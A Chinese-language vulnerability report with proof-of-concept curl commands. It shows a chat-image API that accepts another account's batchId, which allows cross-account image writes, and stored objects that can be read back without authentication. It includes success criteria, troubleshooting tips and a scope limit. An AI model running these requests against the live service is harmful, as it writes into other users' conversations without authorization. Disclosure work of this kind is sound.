# truoux/turstatic POST /api/v1/chat/image 按 batchId 跨账号写入 + 匿名读回

## 结论
客服聊天发图接口只校验 batchId 格式，不校验该 batch 是否属于当前会话，
也不校验上传者与 c2c 订单的关系。因此可以：
1. 用 A 的会话把图片写进 B 的 batch（跨账号写入被接受）；
2. 该对象可以通过匿名 URL 直接读回（无需登录、无需签名），形成"可写入 + 可公开读回"的闭环。

## 前置
- 一枚自建低权账号（普通用户）+ 至少一条名下 c2c 订单（拿 batchId 用）
- 另一枚自建账号做对照（证明跨账号）
- 直连：`--noproxy '*'` + `--resolve api.turstatic.com:443:13.228.139.150`

## 复现
```bash
H=api.turstatic.com; IP=13.228.139.150
C=(--noproxy '*' -sk --http1.1 --resolve $H:443:$IP -H "Host: $H" -H 'Content-Type: application/json')

# ① 正常发图（拿自己的 batchId）→ 200 errcode 0，响应回吐对象 URL/key
curl "${C[@]}" -H "Authorization: Bearer <A token>" \
  -d '{"batchId":"<A 的 batchId>","imageKeys":["<fileKey>"]}' https://$H/api/v1/chat/image

# ② 换 B 的 batchId 再发（跨账号）→ 仍 200 errcode 0
curl "${C[@]}" -H "Authorization: Bearer <A token>" \
  -d '{"batchId":"<B 的 batchId>","imageKeys":["<fileKey>"]}' https://$H/api/v1/chat/image

# ③ 匿名读回（不带任何 Cookie/Authorization）
curl -sk --noproxy '*' -o out.png -w '%{http_code} %{size_download}\n' "<上一步回吐的 URL>"
# → 200 + 完整图片字节
```

## 判据（三条同时）
1. 跨账号 batchId 提交返回 `errcode 0`（不是 403/400）
2. 对象键落在与该 batch 对应的前缀下（服务端按 batchId 拼接，客户端不可改前缀）
3. 匿名 GET 该对象 → 200 且字节完整、Content-Type 为图片

## 常见失败原因
- 返回 `invalid_batch_id`：batchId 非 32hex；换真实订单的 batch 再试
- 返回 `storage_metadata_not_found`：该 batch 还没上传过对象，先去 `upload/request` 拿预签名并 PUT
- 匿名读回 403 MissingKey：说明走的是 cdn 直链而非平台读回口，需用响应里回吐的读回 URL
- 走平台 mitm 代理 → TLS 异常，一律 `--noproxy '*'`

## 边界
本条证明"可向他人会话/订单写入图片并可匿名读回"；
不要延伸成"可读取他人已有聊天图片"——读回面仅限自己刚写入的对象。